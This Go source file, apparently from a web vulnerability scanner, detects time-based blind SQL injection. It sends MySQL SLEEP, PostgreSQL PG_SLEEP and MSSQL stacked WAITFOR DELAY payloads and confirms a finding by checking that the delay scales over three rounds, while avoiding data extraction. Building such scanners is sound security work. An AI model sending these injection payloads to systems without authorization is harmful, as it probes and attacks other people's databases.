package blindsqli

import (
	"context"
	"fmt"
	"time"
)

const (
	sqlSleepSeconds    = 5
	sqlMinTimingGap    = 4 * time.Second
	sqlScalingRatioMin = 1.4 // see cmdinjection/timing.go's identical constant for the full rationale

	// sqlThirdConfirmMultiplier/sqlThirdConfirmRatioMin and
	// sqlBaselineVarianceFloor mirror cmdinjection/timing.go's identical
	// fix -- see that file's doc comments for the full live false-
	// positive this closes (a target with volatile baseline latency
	// coincidentally clearing a 1.4x doubling-round ratio with zero real
	// sleep ever executing).
	sqlThirdConfirmMultiplier = 5
	sqlThirdConfirmRatioMin   = 2.5
	sqlBaselineVarianceFloor  = 2 * time.Second
)

// timingCondition is one database engine's boolean-context expression
// that delays execution by N seconds while always evaluating true --
// reused through the SAME sqlContext.wrap functions boolean-blind
// detection already uses (numeric/single-quoted/double-quoted), since
// the injection SHAPE is identical; only the condition text differs.
type timingCondition struct {
	engine string
	cond   func(seconds int) string
}

var timingConditions = []timingCondition{
	{"MySQL/MariaDB", func(s int) string { return fmt.Sprintf("SLEEP(%d)=0", s) }},
	// SELECT 1 FROM PG_SLEEP(n) returns exactly one row valued 1 once the
	// delay elapses -- a real, boolean-embeddable sleep-and-true idiom,
	// not a guess (pg_sleep() itself returns void and can't be compared
	// directly).
	{"PostgreSQL", func(s int) string { return fmt.Sprintf("(SELECT 1 FROM PG_SLEEP(%d))=1", s) }},
}

// mssqlStackedTimingSuffix is a separate, simpler technique: MSSQL's
// WAITFOR DELAY is a STATEMENT, not a boolean expression, so it can't
// be embedded via the AND(condition) wrapping every other technique in
// this package uses -- it needs a stacked query instead (a second
// statement appended after a semicolon), which only works when the
// driver/framework allows multiple batched statements per query
// (common for ASP.NET/PDO_SQLSRV against MSSQL, unlike MySQL/PHP's
// mysqli which normally rejects multi-statement queries outright).
func mssqlStackedTimingSuffix(seconds int) string {
	return fmt.Sprintf("; WAITFOR DELAY '0:0:%d'--", seconds)
}

// testTimingBlindSQLi tries each sqlContext x timingCondition pair
// (plus the separate MSSQL stacked-query form) using the exact same
// proportional-scaling discipline as cmdinjection/timing.go: a first
// confirmation at sqlSleepSeconds, a second at double that duration,
// and the OBSERVED delay must scale up by at least sqlScalingRatioMin --
// not just reproduce a fixed delay -- to rule out a WAF/CDN's own
// reproducible throttle penalty on recognized attack-shaped payloads
// masquerading as a real injected sleep. Deliberately does NOT attempt
// data extraction: each extracted bit would need its own multi-second
// delay, which would multiply an already-heavy extraction budget into
// many extra minutes per parameter -- confirmed-injectable is reported
// honestly without it instead.
func testTimingBlindSQLi(ctx context.Context, f fetcher, original, label, findingURL string, onAttempt func(string)) (Finding, bool) {
	return timingBlindSQLiProbe(ctx, f, original, label, findingURL, sqlSleepSeconds, sqlMinTimingGap, sqlBaselineVarianceFloor, timingConditions, mssqlStackedTimingSuffix, onAttempt)
}

// timingBlindSQLiProbe is the parameterized implementation behind
// testTimingBlindSQLi -- split out so tests can use a short sleep
// duration and small gap/variance floors instead of the real
// 5s/4s/2s defaults, the same reason cmdinjection/timing.go's
// timingBlindProbe exists separately from testTimingBlind. conds and
// stackedSuffix are likewise parameterized (rather than always using
// the package-level timingConditions/mssqlStackedTimingSuffix) purely
// so wafbypass.go's obfuscated fallback can reuse this exact same
// proportional-scaling confirmation logic unmodified with a different,
// comment-obfuscated payload set -- see its own doc comment.
func timingBlindSQLiProbe(ctx context.Context, f fetcher, original, label, findingURL string, sleepSecs int, gapFloor, varianceFloor time.Duration, conds []timingCondition, stackedSuffix func(int) string, onAttempt func(string)) (Finding, bool) {
	base1Start := time.Now()
	_, _, _, err := f(ctx, original)
	baseElapsed1 := time.Since(base1Start)
	if err != nil {
		return Finding{}, false
	}
	base2Start := time.Now()
	_, _, _, err = f(ctx, original)
	baseElapsed2 := time.Since(base2Start)
	if err != nil {
		return Finding{}, false
	}
	if variance := sqlAbsDuration(baseElapsed2 - baseElapsed1); variance >= varianceFloor {
		return Finding{}, false // this target's own latency is too volatile to trust a timing oracle against reliably -- see sqlBaselineVarianceFloor's doc comment
	}
	baseElapsed := baseElapsed1
	if baseElapsed2 > baseElapsed {
		baseElapsed = baseElapsed2
	}

	type timingAttempt struct {
		name    string
		payload func(seconds int) string
	}
	var attempts []timingAttempt
	for _, sc := range contexts {
		sc := sc
		for _, tc := range conds {
			tc := tc
			attempts = append(attempts, timingAttempt{
				name:    fmt.Sprintf("%s, %s", sc.name, tc.engine),
				payload: func(seconds int) string { return sc.wrap(original, tc.cond(seconds)) },
			})
		}
	}
	if stackedSuffix != nil {
		attempts = append(attempts, timingAttempt{
			name:    "MSSQL stacked WAITFOR",
			payload: func(seconds int) string { return original + stackedSuffix(seconds) },
		})
	}

	secondSleepSecs := sleepSecs * 2
	thirdSleepSecs := sleepSecs * sqlThirdConfirmMultiplier
	for _, a := range attempts {
		if ctx.Err() != nil {
			return Finding{}, false
		}
		if onAttempt != nil {
			onAttempt(fmt.Sprintf("trying time-based blind SQLi (%s) in %s", a.name, label))
		}
		payload1 := a.payload(sleepSecs)
		start1 := time.Now()
		_, _, rawReq1, err := f(ctx, payload1)
		elapsed1 := time.Since(start1)
		if err != nil || !sqlIsDelayed(baseElapsed, elapsed1, gapFloor) {
			continue
		}

		payload2 := a.payload(secondSleepSecs)
		start2 := time.Now()
		_, _, _, err = f(ctx, payload2)
		elapsed2 := time.Since(start2)
		if err != nil || !sqlIsDelayed(baseElapsed, elapsed2, gapFloor) {
			continue // didn't reproduce at all -- treat the first as a one-off fluke
		}

		gap1 := elapsed1 - baseElapsed
		gap2 := elapsed2 - baseElapsed
		if !sqlScalesProportionally(gap1, gap2, sqlScalingRatioMin) {
			continue // reproduced, but didn't scale with the requested duration -- looks like a WAF/CDN's own fixed throttle delay
		}

		// Third, decisive round -- see sqlThirdConfirmMultiplier's doc
		// comment: a target with volatile baseline latency can pass the
		// doubling round purely by coincidence, with zero real sleep
		// ever executing (a real live false positive of exactly this
		// shape was found and fixed in cmdinjection's identical check).
		payload3 := a.payload(thirdSleepSecs)
		start3 := time.Now()
		_, _, _, err = f(ctx, payload3)
		elapsed3 := time.Since(start3)
		if err != nil || !sqlIsDelayed(baseElapsed, elapsed3, gapFloor) {
			continue
		}
		gap3 := elapsed3 - baseElapsed
		if !sqlScalesProportionally(gap1, gap3, sqlThirdConfirmRatioMin) {
			continue // doubling looked plausible, but a much larger requested sleep didn't scale proportionally either
		}

		return Finding{
			Title: "Time-based blind SQL injection confirmed via " + label, Severity: SeverityHigh, Exploited: true,
			Description: fmt.Sprintf("Injecting a %ds SQL sleep condition (%s) into %s made the response take ~%s "+
				"longer than baseline, doubling the requested sleep to %ds made the delay scale up proportionally "+
				"to ~%s over baseline, and a third, much larger request (%ds) scaled up proportionally again to ~%s "+
				"over baseline -- ruling out ordinary network/GC jitter (which wouldn't reproduce), a WAF/CDN's own "+
				"fixed throttle delay on recognized attack payloads (which would reproduce identically regardless of "+
				"the requested duration, not scale with it), AND a target whose own baseline latency is simply "+
				"volatile (which a coincidental doubling-round pass alone can't rule out, but a much larger third "+
				"confirmation practically can). Data extraction was not attempted for this technique (each extracted "+
				"bit would need its own multi-second delay) -- verify manually, or re-check whether the same "+
				"parameter also confirms via the boolean-blind technique, which does extract.",
				sleepSecs, a.name, label, gap1.Round(time.Millisecond), secondSleepSecs, gap2.Round(time.Millisecond),
				thirdSleepSecs, gap3.Round(time.Millisecond)),
			Evidence: fmt.Sprintf("baseline=%s (variance between two samples: %s), injected(sleep %d)=%s (+%s), "+
				"injected(sleep %d)=%s (+%s), injected(sleep %d)=%s (+%s)",
				baseElapsed.Round(time.Millisecond), sqlAbsDuration(baseElapsed2-baseElapsed1).Round(time.Millisecond),
				sleepSecs, elapsed1.Round(time.Millisecond), gap1.Round(time.Millisecond),
				secondSleepSecs, elapsed2.Round(time.Millisecond), gap2.Round(time.Millisecond),
				thirdSleepSecs, elapsed3.Round(time.Millisecond), gap3.Round(time.Millisecond)),
			URL: findingURL, RawRequest: rawReq1,
		}, true
	}
	return Finding{}, false
}

func sqlIsDelayed(baseline, candidate, gapFloor time.Duration) bool {
	return candidate-baseline >= gapFloor
}

func sqlScalesProportionally(gap1, gap2 time.Duration, ratioMin float64) bool {
	if gap1 <= 0 {
		return false
	}
	return float64(gap2)/float64(gap1) >= ratioMin
}

func sqlAbsDuration(d time.Duration) time.Duration {
	if d < 0 {
		return -d
	}
	return d
}
